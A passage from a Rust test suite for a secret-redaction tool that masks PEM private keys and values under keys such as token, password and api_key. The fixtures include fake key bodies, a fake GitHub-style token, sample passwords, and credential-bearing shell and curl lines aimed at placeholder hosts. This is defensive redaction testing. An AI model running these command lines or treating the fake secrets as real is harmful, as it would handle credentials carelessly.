        assert_eq!(
            credential_scrub(&closed),
            format!("{head}\"private_key\":\"{PEM_NO_END_MARKER}")
        );
    }

    // ---- chela#404 round 5: INLINE needs source-literal evidence, everything else is open ----

    const R5_BODY: &str = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7";

    fn r5_plain(single_shot: &str) -> String {
        single_shot.replace(PEM_NO_END_MARKER, "[REDACTED:private-key]")
    }

    /// The text cut into lines and fed through the carry, as the monitor does.
    fn r5_segmented(text: &str) -> String {
        let mut inside = PemCarry::Clear;
        text.split_inclusive('\n')
            .map(|seg| credential_scrub_carry(seg, &mut inside))
            .collect()
    }

    #[test]
    fn r5_a_header_with_any_trailing_text_is_an_open_block() {
        for suffix in [
            "$",
            "^M$",
            "\x1b[0m",
            "  # comment",
            " 2026-12-24T10:00:00Z",
            " ```",
            " (key)",
            ":",
            " [pid 42]",
            "\t",
            "\r",
        ] {
            for end in [true, false] {
                let mut t = format!("before\n-----BEGIN PRIVATE KEY-----{suffix}\n");
                for _ in 0..4 {
                    t.push_str(&format!("{R5_BODY}{suffix}\n"));
                }
                if end {
                    t.push_str(&format!("-----END PRIVATE KEY-----{suffix}\nafter\n"));
                }
                let one = credential_scrub(&t);
                let ctx = format!("{suffix:?} end={end}");
                assert!(!one.contains("MIIEvQ"), "single-shot leaks: {ctx}");
                let want = if end {
                    format!("before\n[REDACTED:private-key]{suffix}\nafter\n")
                } else {
                    format!("before\n{PEM_NO_END_MARKER}")
                };
                assert_eq!(one, want, "{ctx}");
                assert_eq!(r5_segmented(&t), r5_plain(&want), "carry: {ctx}");
            }
        }
    }

    /// A unterminated block says so in the marker, and keeps the `[REDACTED:private-key` prefix.
    #[test]
    fn r5_an_unterminated_block_says_the_rest_was_withheld() {
        assert!(PEM_NO_END_MARKER.starts_with("[REDACTED:private-key"));
        assert!(is_marker_label(
            &PEM_NO_END_MARKER["[REDACTED:".len()..PEM_NO_END_MARKER.len() - 1]
        ));
        let out = credential_scrub("grep:\nf.pem:1:-----BEGIN PRIVATE KEY-----\nf2:7:other\n");
        assert_eq!(out, format!("grep:\nf.pem:1:{PEM_NO_END_MARKER}"));
    }

    #[test]
    fn r5_other_separators_between_an_unterminated_header_and_its_body_leak_nothing() {
        let b = R5_BODY;
        let h = "-----BEGIN PRIVATE KEY-----";
        for sep in [
            "\\\\n", "%0A", "\\u000a", "\t", "  ", "<br>", "|", "\r", "\\n", "\\r\\n", " ", "",
        ] {
            let t = format!("{h}{sep}{b}{sep}{b}");
            let out = credential_scrub(&t);
            assert!(!out.contains("MIIEvQ"), "{sep:?}: {out:?}");
            assert_eq!(out, PEM_NO_END_MARKER, "{sep:?}");
        }
        for t in [
            format!("log {{\"msg\":\"{h}\\\\n{b}\\\\n{b}"),
            format!("\"{h}\\n{b}\\n{b}"),
        ] {
            let out = credential_scrub(&t);
            assert!(!out.contains("MIIEvQ"), "{t:?}: {out:?}");
        }
    }

    #[test]
    fn r5_prose_before_a_header_is_an_open_block_a_documented_trade_off() {
        let out = credential_scrub("// -----BEGIN PRIVATE KEY----- is the header\nfn f() {}\n");
        assert_eq!(out, format!("// {PEM_NO_END_MARKER}"));
    }

    #[test]
    fn r5_property_the_segmented_carry_equals_the_single_shot_scrub() {
        let pool = [
            "plain",
            "-----BEGIN PRIVATE KEY-----",
            "-----BEGIN RSA PRIVATE KEY-----$",
            "  -----BEGIN OPENSSH PRIVATE KEY-----\x1b[0m",
            "log -----BEGIN PRIVATE KEY----- [pid 1]",
            "x = \"-----BEGIN PRIVATE KEY-----\\n\";",
            "k = '-----BEGIN PRIVATE KEY-----\\nMIIEvQIBADANBgkqhkiG9w0B' + z",
            "{\"k\":\"-----BEGIN PRIVATE KEY-----\\nMIIEvQIBADANBgkqhkiG9w0B",
            "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC",
            "-----END PRIVATE KEY-----",
            "-----END RSA PRIVATE KEY-----$",
            "\"-----BEGIN PRIVATE KEY-----\" \"-----END PRIVATE KEY-----\"",
            "ghp_J9kQJ9kQJ9kQJ9kQJ9kQJ9kQJ9kQJ9kQJ9kQ",
        ];
        let mut state = 20_261_224_u64;
        let mut next = move |n: u64| {
            state = state
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (state >> 33) % n
        };
        for run in 0..3000 {
            let mut t = String::new();
            for _ in 0..1 + next(12) {
                t.push_str(pool[next(pool.len() as u64) as usize]);
                t.push_str(if next(4) == 0 { "\r\n" } else { "\n" });
            }
            assert_eq!(
                r5_segmented(&t),
                r5_plain(&credential_scrub(&t)),
                "run {run}: {t:?}"
            );
        }
    }

    // ---- chela#404 round 6: a quoted header followed by raw body lines is an open block ------

    const R6_HDR: &str = "-----BEGIN PRIVATE KEY-----";
    const R6_END: &str = "-----END PRIVATE KEY-----";

    fn r6_body(prefix: &str, n: usize, eol: &str) -> String {
        (0..n)
            .map(|i| format!("{prefix}MIIEJ9kQ{i:03}{}{eol}", "Zz09".repeat(10)))
            .collect()
    }

    #[test]
    fn r6_a_quoted_header_followed_by_raw_body_lines_leaks_no_body() {
        let h = R6_HDR;
        let rsa = "-----BEGIN RSA PRIVATE KEY-----";
        let ec = "-----BEGIN EC PRIVATE KEY-----";
        let end = R6_END;
        let b = r6_body("", 3, "\n");
        let crlf = r6_body("", 3, "\r\n");
        let indented = r6_body("  ", 3, "\n");
        let cases = [
            format!("x='{h}'\n\n{indented}{end}\nafter\n"),
            format!("k: \"{rsa}\" and 'x'\r\n{crlf}{end}\r\nafter\r\n"),
            format!("echo \"{h} # \"\n{}", r6_body("> ", 3, "\n")),
            format!("printf '%s' '{ec}'\n\n{}", r6_body("\"", 3, "\n")),
            format!("{{\"key\":\"{h}\",\n{b}{end}\nafter\n"),
            format!("{{\"key\":\"{h}\",\n{}{end}\nafter\n", r6_body("> ", 3, "\n")),
            format!("{{\"key\":\"{h}\",\n{}{end}\nafter\n", r6_body("# ", 3, "\n")),
            format!("{{\"key\":\"{h}\",\n{}{end}\nafter\n", r6_body("| ", 3, "\n")),
            format!("{{\"key\":\"{h}\",\n{}{end}\nafter\n", r6_body("\x1b[0m", 3, "\n")),
            format!("{{\"key\":\"{h}\",\n{}{end}\nafter\n", r6_body("2026-12-24T10:00:00Z ", 3, "\n")),
            format!("{{\"key\":\"{h}\",\n{}{end}\nafter\n", r6_body("k.pem:2:", 3, "\n")),
            format!("don't \"{h}\" it's here\n{b}{end}\nafter\n"),
            format!("\"a\" '{rsa} it's\n{b}"),
            format!("x = '{h}'\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,0A1B\n\n{b}{end}\nafter\n"),
        ];
        for (n, t) in cases.iter().enumerate() {
            let out = credential_scrub(t);
            assert!(
                !out.contains("MIIEJ9kQ") && !out.contains("Zz09"),
                "case {n}: {out:?}"
            );
            assert!(!out.contains("Proc-Type"), "case {n}: {out:?}");
            assert_eq!(
                out.contains("after"),
                t.contains("after"),
                "case {n}: {out:?}"
            );
            assert_eq!(r5_segmented(t), r5_plain(&out), "carry case {n}");
        }
    }

    /// Reviewer A's generator idea: quote pairs and apostrophes on the header line, body on the
    /// next lines with every prefix. No body line may survive; the one-shot and the carry agree.
    #[test]
    fn r6_generated_documents_leak_no_body_and_the_carry_agrees() {
        let seeds: Vec<u64> = std::env::var("CHELA_SUPERSET_SEEDS")
            .ok()
            .map(|v| v.split(',').filter_map(|x| x.trim().parse().ok()).collect())
            .unwrap_or_else(|| vec![6_060_842, 1_729, 299_792, 4_815_162, 2_342, 8_675_309]);
        let runs: usize = std::env::var("CHELA_SUPERSET_RUNS")
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(500);
        let kinds = [
            "PRIVATE KEY",
            "RSA PRIVATE KEY",
            "EC PRIVATE KEY",
            "OPENSSH PRIVATE KEY",
        ];
        let heads = [
            "",
            "x='",
            "k: \"",
            "don't \"",
            "it's '",
            "\"a\" '",
            "{\"key\":\"",
            "echo \"",
            "printf '%s' '",
            "> ",
            "  ",
            "# ",
            "2026-12-24 INFO ",
            "k.pem:1:",
            "`",
            "\x1b[1m",
        ];
        let tails = [
            "", "'", "\"", "\",", "' it's", "\" # ", "' \"b\"", " it's", "$", ":",
        ];
        let line_prefixes = [
            "",
            "> ",
            "# ",
            "| ",
            "\x1b[0m",
            "2026-12-24T10:00:00Z ",
            "k.pem:2:",
            "  ",
            "\"",
        ];
        let (mut docs, mut leaks) = (0, 0);
        for seed in seeds {
            let mut state = seed;
            let mut next = move |n: u64| {
                state = state
                    .wrapping_mul(6_364_136_223_846_793_005)
                    .wrapping_add(1_442_695_040_888_963_407);
                (state >> 33) % n
            };
            for _ in 0..runs {
                let kind = kinds[next(4) as usize];
                let eol = if next(3) == 0 { "\r\n" } else { "\n" };
                let pre = line_prefixes[next(line_prefixes.len() as u64) as usize];
                let mut t = format!(
                    "before{eol}{}-----BEGIN {kind}-----{}{eol}",
                    heads[next(heads.len() as u64) as usize],
                    tails[next(tails.len() as u64) as usize]
                );
                for _ in 0..next(3) {
                    t.push_str(eol);
                }
                t.push_str(&r6_body(pre, 2 + next(4) as usize, eol));
                let end = next(3) != 0;
                if end {
                    t.push_str(&format!("{pre}-----END {kind}-----{eol}after{eol}"));
                }
                let out = credential_scrub(&t);
                docs += 1;
                if out.contains("MIIEJ9kQ") || out.contains("Zz09") {
                    leaks += 1;
                    eprintln!("LEAK {t:?} -> {out:?}");
                }
                assert_eq!(r5_segmented(&t), r5_plain(&out), "carry: {t:?}");
            }
        }
        eprintln!("r6 generated: {docs} documents, {leaks} leaks");
        assert_eq!(leaks, 0);
    }

    /// A header whose evidence lies outside the windows is an open block, and a multi-megabyte
    /// single line stays linear.
    #[test]
    fn r6_a_huge_single_line_scrubs_in_bounded_time_and_far_evidence_is_open() {
        let limit = std::time::Duration::from_secs(if cfg!(debug_assertions) { 30 } else { 2 });
        for unit in [
            format!("x {R6_HDR} {R6_END} "),
            format!("\"{R6_HDR}\" "),
            format!("'{R6_HDR}' \"{R6_HDR}\\n\" "),
            format!("\"{R6_HDR} "),
        ] {
            let text = unit.repeat(4_000_000 / unit.len());
            let t0 = std::time::Instant::now();
            let out = credential_scrub(&text);
            assert!(
                t0.elapsed() < limit,
                "{:?}: {:?}",
                &unit[..12],
                t0.elapsed()
            );
            assert!(!out.contains("BEGIN PRIVATE"), "{:?}", &unit[..12]);
        }
        // The opening quote is further back than the window: not a source literal.
        let far = format!(
            "\"{}{R6_HDR}\"\n{}",
            "y".repeat(4 * 1024 + 8),
            r6_body("", 2, "\n")
        );
        let out = credential_scrub(&far);
        assert!(!out.contains("MIIEJ9kQ"), "{out:?}");
        // The closing quote is further ahead than the window.
        let far = format!(
            "\"{R6_HDR}{}\"\n{}",
            "y".repeat(64 * 1024 + 8),
            r6_body("", 2, "\n")
        );
        assert!(!credential_scrub(&far).contains("MIIEJ9kQ"));
    }

    // ---- chela#404 round 7: every header is an open block (reviewer A's r6 shapes) -----------

    fn r7_leaks(out: &str) -> bool {
        ["Zz0", "z09", "09Z", "9Zz", "Zz-", "z-_", "-_Z"]
            .iter()
            .any(|n| out.contains(n))
    }

    /// Body text in the shape `shape`, `n` lines, lines joined with `eol`.
    fn r7_body(shape: usize, n: usize, eol: &str) -> String {
        let run = |w: usize, alpha: &str| -> String { alpha.chars().cycle().take(w).collect() };
        (0..n)
            .map(|i| match shape {
                0 => run(6 + i % 10, "Zz09"),
                1 => run(15, "Zz09"),
                2 => format!("{} {}\\{}", run(8, "Zz09"), run(9, "Zz09"), run(12, "Zz09")),
                3 if i == 0 => run(8, "Zz09"),
                4 if i == 0 => ["\",", "'", "]", "},", "// note", "```"][n % 6].to_string(),
                7 => run(64, "Zz-_"),
                _ => run(64, "Zz09"),
            })
            .map(|l| format!("{l}{eol}"))
            .collect()
    }

    #[test]
    fn r7_header_open_block_leaks_no_body_whatever_the_shape_of_the_body() {
        let h = R6_HDR;
        let end = R6_END;
        let heads = [
            format!("x='{h}'"),
            format!("{{\"key\":\"{h}\","),
            format!("don't \"{h}\" it's"),
            format!("echo \"{h}\""),
            h.to_string(),
            // The body glued after the closing quote of the header line.
            format!("x = \"{h}\" ZzZz09Zz09Zz09"),
        ];
        let mut docs = 0;
        for head in &heads {
            for shape in 0..8 {
                for (n, eol) in [(1, "\n"), (4, "\n"), (4, "\r\n"), (8, "\r"), (2, "\r")] {
                    for with_end in [true, false] {
                        let sep = if eol == "\r" { "\r" } else { "\n" };
                        let mut t = format!("before{sep}{head}{sep}");
                        t.push_str(&r7_body(shape, n.max(2), eol));
                        if with_end {
                            t.push_str(&format!("{end}{sep}after{sep}"));
                        }
                        let out = credential_scrub(&t);
                        docs += 1;
                        assert!(!r7_leaks(&out), "shape {shape} {head:?} {eol:?}: {out:?}");
                        assert_eq!(out.contains("after"), with_end, "{out:?}");
                        assert_eq!(r5_segmented(&t), r5_plain(&out), "carry {t:?}");
                    }
                }
            }
        }
        assert_eq!(docs, 480);
    }

    #[test]
    fn r7_every_header_is_an_open_block_even_a_source_literal() {
        for (src, want) in [
            (
                "let a = \"-----BEGIN RSA PRIVATE KEY-----\\n\";\nlet b = 2;\n".to_string(),
                format!("let a = \"{PEM_NO_END_MARKER}"),
            ),
            (
                "p = \"-----BEGIN PRIVATE KEY-----\\nAAAA\\n-----END PRIVATE KEY-----\"; z\n"
                    .to_string(),
                "p = \"[REDACTED:private-key]\"; z\n".to_string(),
            ),
            (
                "x = '-----BEGIN PRIVATE KEY-----'\n\nlet y = 2;\n".to_string(),
                format!("x = '{PEM_NO_END_MARKER}"),
            ),
        ] {
            assert_eq!(credential_scrub(&src), want, "{src:?}");
            assert_eq!(r5_segmented(&src), r5_plain(&want), "carry {src:?}");
        }
    }

    // ---- chela#44: a credential key owns its value at any length (rule A, Rules::New) --------

    /// Every row's `secret` is hidden on both producer paths, and the one-line result is a
    /// fixed point ([`hidden`]).
    #[test]
    fn a44_short_values_under_credential_keys_are_masked() {
        for (input, secret) in [
            ("token=Z", "Z"),
            ("x token=Z", "Z"),
            ("secret=hunter2", "hunter2"),
            ("pwd=abc", "abc"),
            ("api_key=abc123", "abc123"),
            ("apikey=abc", "abc"),
            ("api-key=Q1", "Q1"),
            ("x X-Amz-Signature=abc", "abc"),
            ("signature=Q2", "Q2"),
            ("x_credential=Q3", "Q3"),
            ("passphrase=Q4", "Q4"),
            ("db_secret=x9", "x9"),
            ("build_token=Z", "Z"),
            ("MY_TOKEN=Z", "Z"),
            ("Api_Key=Q5", "Q5"),
            ("access_token=abc123", "abc123"),
            ("export TOKEN=abc", "abc"),
            ("TOKEN=Qx9 cmd", "Qx9"),
            (
                "curl \"https://h.invalid/p?a=1&token=abc123&b=2\"",
                "abc123",
            ),
            ("token=\"ab\"", "ab"),
            ("TOKEN=\"ab cd\" tail", "ab cd"),
            ("token='Q6'", "Q6"),
            ("A=1\nTOKEN=Z\nB=2", "Z"),
            ("A=1\r\nTOKEN=Z\r\nB=2", "Z"),
            ("{\"cmd\":\"a\\nTOKEN=Q7 b\"}", "Q7"),
            ("{\"secret\":\"s3\"}", "s3"),
            ("{\"secret\" : \"s3\"}", "s3"),
            ("{'token': 'Q8'}", "Q8"),
            ("secret: \"s3\"", "s3"),
            ("api_key: 'Q9'", "Q9"),
            ("{\"o\":\"{\\\"secret\\\":\\\"Qz\\\"}\"}", "Qz"),
            ("x pwd=hunter2", "hunter2"),
            ("x access_token=abc123", "abc123"),
        ] {
            hidden(input, secret);
        }
    }

    /// The name must END in the credential word, and the decoys stay what they are.
    #[test]
    fn a44_key_must_end_the_name_stays_visible() {
        for kept in [
            "token_count=5",
            "api_key_env=OPENAI_KEY",
            "x tokens=Z",
            "x token_limit=Z",
            "tokenizer=x",
            "secret_name=db",
            "x response=Z",
            "x retry=1",
            "x max_response=Z",
            "xtoken=Z",
            "token = abc",
            "token: reached",
            "secret: s3",
            "max_token: reached",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
            assert_eq!(scrub_one_line(kept), kept, "{kept}");
        }
    }

    /// The named exceptions (E1-E5 of the plan); everything else under a key in N is masked.
    #[test]
    fn a44_exceptions_are_explicit() {
        for kept in [
            // E1: an empty value, a comparison.
            "token=",
            "x token= y",
            "password==x",
            "token==",
            // E2: a value that is only markers.
            "token=[REDACTED:github-token]",
            // E3: a shell/env reference.
            "token=$TOKEN",
            "token=${TOKEN}",
            "password=$HOME",
            // E4: a printf placeholder.
            "token=%s",
            "secret=%G?",
            // E5: a call.
            "x token=client.send(x)",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
            assert_eq!(scrub_one_line(kept), kept, "{kept}");
        }
        // A percent-escape is a value, not a placeholder.
        hidden("token=%2F", "%2F");
        for kept in ["token=%s%d", "x secret=%-10.3f y", "pwd=%G?"] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
    }

    /// Round 2 (review A I2 + two Mediums): only a value made entirely of printf placeholders is
    /// exempt; a `$'..'`/`$"..."` string is a literal, not a reference; a quote glued inside
    /// a value is part of it up to the next blank.
    #[test]
    fn a44_r2_percent_ansi_c_and_glued_quotes_are_masked() {
        for (input, secret) in [
            ("password=Tr0ub%dor", "ub%dor"),
            (
                "x password=Xk9%mP2qLr7vT1wZ8nB4yH6 psql",
                "mP2qLr7vT1wZ8nB4yH6",
            ),
            ("api_key=Ab%Zx9", "Ab%Zx9"),
            ("token=SECRETQQ%s", "SECRETQQ"),
            ("token=%/", "%/"),
            ("token=$'hunter2'", "hunter2"),
            ("token=$\"hunter2\" x", "hunter2"),
            ("TOKEN=ab\"cd\"ZQZQ", "ZQZQ"),
            ("TOKEN=ab\"cd\"ZQZQ", "cd"),
            ("token=\"\"hunter2", "hunter2"),
            ("token=''hunter2 tail", "hunter2"),
            // Addendum (reviews A+B): a call is exempt only when the whole value is one.
            ("x API_KEY=QV(JZ", "QV(JZ"),
            (
                "password=Xk9mP2qLr7vT1wZ8nB4yH6(1)",
                "Xk9mP2qLr7vT1wZ8nB4yH6",
            ),
            ("token=f(x)SECRETQQ", "SECRETQQ"),
            ("x password=Passw0rd(1) y", "Passw0rd"),
        ] {
            hidden(input, secret);
        }
        for kept in [
            "token=get_token()",
            "x token=client.send(x) y",
            "{\"cmd\":\"TOKEN=$X\"}",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
        // A quote that closes a JSON string ends the value; the JSON around it stays.
        assert_eq!(
            pattern_scrub("{\"cmd\":\"export TOKEN=abc\",\"n\":1}"),
            "{\"cmd\":\"export TOKEN=[REDACTED:auth-param]\",\"n\":1}"
        );
        assert_eq!(
            pattern_scrub("x password=Xk9%mP2qLr7vT1wZ8nB4yH6 psql"),
            "x password=[REDACTED:auth-param] psql"
        );
        assert_eq!(
            pattern_scrub("x TOKEN=ab\"cd\"ZQZQ tail"),
            "x TOKEN=[REDACTED:auth-param] tail"
        );
        assert_eq!(
            pattern_scrub("token=$'a b' tail"),
            "token=$'[REDACTED:auth-param]' tail"
        );
    }

    /// The mask ends where the value ends: comment, query tail, command and next line stay.
    #[test]
    fn a44_tail_survives() {
        for (input, want) in [
            ("x token=Z  # keep", "x token=[REDACTED:auth-param]  # keep"),
            (
                "https://h.invalid/p?left=ok&token=Z&right=ok",
                "https://h.invalid/p?left=ok&token=[REDACTED:auth-param]&right=ok",
            ),
            ("TOKEN=abc cmd", "TOKEN=[REDACTED:auth-param] cmd"),
            ("export token=Z", "export token=[REDACTED:auth-param]"),
            (
                "curl \"https://h.invalid/p?a=1&token=abc123&b=2\"",
                "curl \"https://h.invalid/p?a=1&token=[REDACTED:auth-param]&b=2\"",
            ),
            ("A=1\nTOKEN=Z\nB=2", "A=1\nTOKEN=[REDACTED:auth-param]\nB=2"),
            ("token=abc\ndef", "token=[REDACTED:auth-param]\ndef"),
            (
                "x secret=Z; echo ok",
                "x secret=[REDACTED:auth-param]; echo ok",
            ),
            (
                "{\"secret\":\"s3\",\"n\":1}",
                "{\"secret\":\"[REDACTED:auth-param]\",\"n\":1}",
            ),
            (
                "secret: \"s3\" # c",
                "secret: \"[REDACTED:auth-param]\" # c",
            ),
            ("token='ab' x", "token='[REDACTED:auth-param]' x"),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input:?}");
        }
        for (input, tail) in [
            ("x token=Z  # keep", "  # keep"),
            ("?left=ok&token=Z&right=ok", "&right=ok"),
            ("TOKEN=abc cmd", " cmd"),
        ] {
            let out = scrub_one_line(input);
            assert!(
                out.ends_with(tail) && !out.contains("=Z"),
                "{input:?} -> {out:?}"
            );
        }
    }

    /// A `$` inside a value does not end it (only a `$` that opens it is a reference).
    #[test]
    fn a44_dollar_inside_value() {
        for input in ["token=ab$cd", "password=ab$cd", "x secret=Q$Q y"] {
            let out = pattern_scrub(input);
            assert!(
                !out.contains("$") && out.contains("=[REDACTED:auth-param]"),
                "{input} -> {out}"
            );
            hidden(input, if input.contains("Q$Q") { "Q$Q" } else { "cd" });
        }
    }

    /// Round 3 (review B I1 + M1): an escaped-quote opener with an unescaped closing quote is
    /// not a closed string: the value is masked to the line end, a multibyte character next
    /// to the quote never splits (no panic), and no byte of the value shows.
    #[test]
    fn a44_r3_escaped_opener_with_plain_close_is_masked_whole() {
        for (input, secret) in [
            ("token=\\\"é\"", "é"),
            ("token=\\\"aé\"", "aé"),
            ("passphrase=\\\"語\"", "語"),
            ("pwd=\\'🔑'", "🔑"),
            ("token=\\\"üü\"\n", "üü"),
            ("token=\\\"Z\"", "Z"),
            ("token=\\\"Zq9\"", "Zq9"),
            ("token=\\\\\"abcd\"", "abcd"),
            ("token=\\\\\"abcd\"", "cd"),
        ] {
            hidden(input, secret);
        }
        // Low (review B): a mask-shaped value or a subscript is not a secret.
        for kept in [
            "token=*****",
            "secret=...",
            "x pwd=xxxx y",
            "api_key=os.environ[\"X\"]",
            "token=cfg[\"t\"] tail",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
        for (input, secret) in [("token=**", "**"), ("api_key=Ab9[\"X\"]", "Ab9")] {
            hidden(input, secret);
        }
    }

    /// Round 3 addendum (review A): every exemption is exact. A call is exempt only as a
    /// whole `callee(ARGS)` of literals, digit-free identifiers and nested calls, and never
    /// under a password-type key; a `$` value only as one whole reference; `PWD`/`OLDPWD` are
    /// the shell's directory; `true`/`false`/`null`/digits only off password-type keys.
    #[test]
    fn a44_r3_exemptions_are_exact() {
        for (input, secret) in [
            ("token=f(x)SECRETQQ(y)", "SECRETQQ"),
            ("password=Summer(2024)", "2024"),
            ("password=Password(1)", "Password("),
            ("password=Welcome(123)", "Welcome"),
            ("password=Hunter(two)", "Hunter"),
            ("password=a(Tr0ub4dor)", "Tr0ub4dor"),
            ("x API_KEY=QV(JZ9xk2)", "JZ9xk2"),
            ("token=f(Xk9mP2qLr7vT1wZ8nB4yH6) tail", "Xk9mP2"),
            ("token=Abc.Def(Xk9mP2qLr7vT1wZ8nB4yH6)", "Xk9mP2"),
            ("password=Hunter(two)three)", "three"),
            ("token=f(a)b(c)", "b(c)"),
            ("token=f(x)(y)", "(y)"),
            ("password=os.getenv(\"X\")", "getenv"),
            ("password=getpass.getpass()", "getpass"),
            ("token=${KEY:-default}", "default"),
            ("token=${P}s3cr3t", "s3cr3t"),
            ("token=$P-s3cr3t", "s3cr3t"),
            ("token=$X\"hunter2\"", "hunter2"),
            ("token=$(cat x)hunter2", "hunter2"),
            ("token=$HOME/hunter2", "hunter2"),
            ("token=$ecret123", "ecret123"),
            ("password=12345", "12345"),
            ("secret=true", "true"),
            ("x pwd=abc", "abc"),
        ] {
            hidden(input, secret);
        }
        for kept in [
            "token=get_token()",
            "x token=client.send(x) y",
            "api_key=os.getenv(\"X\")",
            "token=os.environ[\"X\"]",
            "token=f(g(a), \"b\") tail",
            "token=$HOME",
            "token=${TOKEN}",
            "token=$(cat ~/.t) tail",
            "token=`cat f`",
            "PWD=/Users/x/proj",
            "declare -x PWD=\"/home/u\"",
            "OLDPWD=/tmp",
            "HOME=/Users/x\nPWD=/Users/x/proj\nSHLVL=1",
            "token=true",
            "token=null",
            "api_key=12345",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
            assert_eq!(
                scrub_one_line(kept),
                main_one_line(kept),
                "one-line keeps what main keeps: {kept:?}"
            );
        }
    }

    /// Round 3b (review B M): upper-case `PWD`/`OLDPWD` is the shell's directory only when its
    /// value is a path; otherwise it is the ODBC / SQL Server password key. Review A M1: a
    /// password-type key keeps only the `$NAME`/`${NAME}` reference exemption.
    #[test]
    fn a44_r3b_pwd_is_a_directory_only_with_a_path() {
        for (input, secret) in [
            ("Server=db;Uid=sa;PWD=Secret123;", "Secret123"),
            ("docker run -e PWD=Secret123 img", "Secret123"),
            ("x PWD=hunter2 y", "hunter2"),
            ("PWD=\"hunter2\"", "hunter2"),
            // Review A round 3b M1: no `$(..)`/backtick exemption under a password-type key.
            ("password=$(echo hunter2)", "hunter2"),
            ("password=`echo hunter2`", "hunter2"),
            ("PASSWORD=$(echo -n 'hunter2' | base64)", "hunter2"),
            ("pwd=$(pwd)", "$(pwd)"),
        ] {
            hidden(input, secret);
        }
        for kept in [
            "password=$PW",
            "password=${PW}",
            "token=$(cat x)",
            "token=`cat x`",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
        for kept in [
            "PWD=/Users/x/proj",
            "PWD=~/proj",
            "PWD=$HOME/proj",
            "PWD=${HOME}/proj",
            "declare -x PWD=\"/home/u\"",
            "OLDPWD=/tmp",
            "HOME=/Users/x\nPWD=/Users/x/proj\nSHLVL=1",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
    }

    /// Round 3: values with é / 語 / 🔑 / a combining mark next to every quote and escape form
    /// never panic a sink, never leak, and stay a superset of main. Seeds and runs from
    /// `CHELA_SUPERSET_SEEDS`/`CHELA_SUPERSET_RUNS` (default one seed, 2000 runs).
    #[test]
    fn a44_r3_multibyte_values_never_panic_or_leak() {
        let seeds: Vec<u64> = std::env::var("CHELA_SUPERSET_SEEDS")
            .ok()
            .map(|v| v.split(',').filter_map(|x| x.trim().parse().ok()).collect())
            .unwrap_or_else(|| vec![3]);
        let runs: usize = std::env::var("CHELA_SUPERSET_RUNS")
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(2000);
        let (mut total, mut leaks, mut superset_fail) = (0, 0, 0);
        for seed in seeds {
            let mut state = seed;
            let mut next = move |n: usize| {
                state = state
                    .wrapping_mul(6_364_136_223_846_793_005)
                    .wrapping_add(1_442_695_040_888_963_407);
                ((state >> 33) % n as u64) as usize
            };
            for _ in 0..runs {
                let (text, value) = a44_multibyte_gen(&mut next);
                total += 1;
                let pat = (
                    only_rules(Only::Main, || pattern_scrub(&text)),
                    pattern_scrub(&text),
                );
                let one = (main_one_line(&text), scrub_one_line(&text));
                // Round 3b: also against origin/main's full output (every rule but rule A).
                let full = (without_rule_a(|| pattern_scrub(&text)), pat.1.clone());
                let full_one = (without_rule_a(|| scrub_one_line(&text)), one.1.clone());
                for (main, head) in [&pat, &one, &full, &full_one] {
                    if !hides_what_main_hides(main, head) {
                        superset_fail += 1;
                        eprintln!("SUPERSET {text:?}: main {main:?} / head {head:?}");
                    }
                    if value
                        .as_ref()
                        .is_some_and(|v| bare(head).contains(v.as_str()))
                    {
                        leaks += 1;
                        eprintln!("LEAK {text:?} -> {head:?}");
                    }
                }
            }
        }
        eprintln!(
            "a44 multibyte: {total} inputs, {superset_fail} superset failures, {leaks} leaks"
        );
        assert_eq!((superset_fail, leaks), (0, 0));
    }

    /// One multibyte input for [`a44_r3_multibyte_values_never_panic_or_leak`] and the value
    /// that must be hidden (when the form is one rule A owns).
    fn a44_multibyte_gen(next: &mut impl FnMut(usize) -> usize) -> (String, Option<String>) {
        const KEYS: [&str; 6] = ["token", "passphrase", "pwd", "api_key", "x_secret", "TOKEN"];
        const MB: [&str; 6] = ["é", "語", "🔑", "e\u{301}", "ü", "Q"];
        // (opener, closer, owned): every quote and escape form around the value.
        const FORMS: [(&str, &str, bool); 12] = [
            ("\"", "\"", true),
            ("'", "'", true),
            ("\\\"", "\"", true),
            ("\\'", "'", true),
            ("\\\"", "\\\"", true),
            ("\\\\\"", "\"", true),
            ("\\\\\\\"", "\\\\\\\"", true),
            ("", "", true),
            ("$'", "'", true),
            ("\"\"", "", true),
            ("", "\"", true),
            ("x\"", "\"", true),
        ];
        const AFTER: [&str; 6] = ["", "\n", " tail", "\"}", "\r\n", "Ω"];
        let value: String = (0..1 + next(5)).map(|_| MB[next(MB.len())]).collect();
        let key = KEYS[next(KEYS.len())];
        let (open, close, owned) = FORMS[next(FORMS.len())];
        // `name: v` is rule A's only when the value opens with a quote.
        let colon = next(4) == 0 && open.starts_with(['"', '\'', '\\']) && open != "\"\"";
        let sep = if colon { "\": " } else { "=" };
        let lead = if colon {
            "{\""
        } else {
            ["", "x ", "\\n"][next(3)]
        };
        let text = format!(
            "{lead}{key}{sep}{open}{value}{close}{}",
            AFTER[next(AFTER.len())]
        );
        (text, owned.then_some(value))
    }

    /// Escape for the golden table: one line per row, TAB-separated.
    fn a44_esc(s: &str) -> String {
        let mut o = String::new();
        for c in s.chars() {
            match c {
                '\\' => o.push_str("\\\\"),
                '\t' => o.push_str("\\t"),
                '\n' => o.push_str("\\n"),
                '\r' => o.push_str("\\r"),
                c if c.is_ascii_graphic() || c == ' ' => o.push(c),
                c => o.push_str(&format!("\\u{{{:x}}}", c as u32)),
            }
        }
        o
    }

    /// The golden table's inputs: the plan's boundary rows and 300 generated ones. Self-
    /// contained (not the corpus), so a corpus row added later does not move the table.
    fn a44_golden_inputs() -> Vec<String> {
        let mut v = Vec::new();
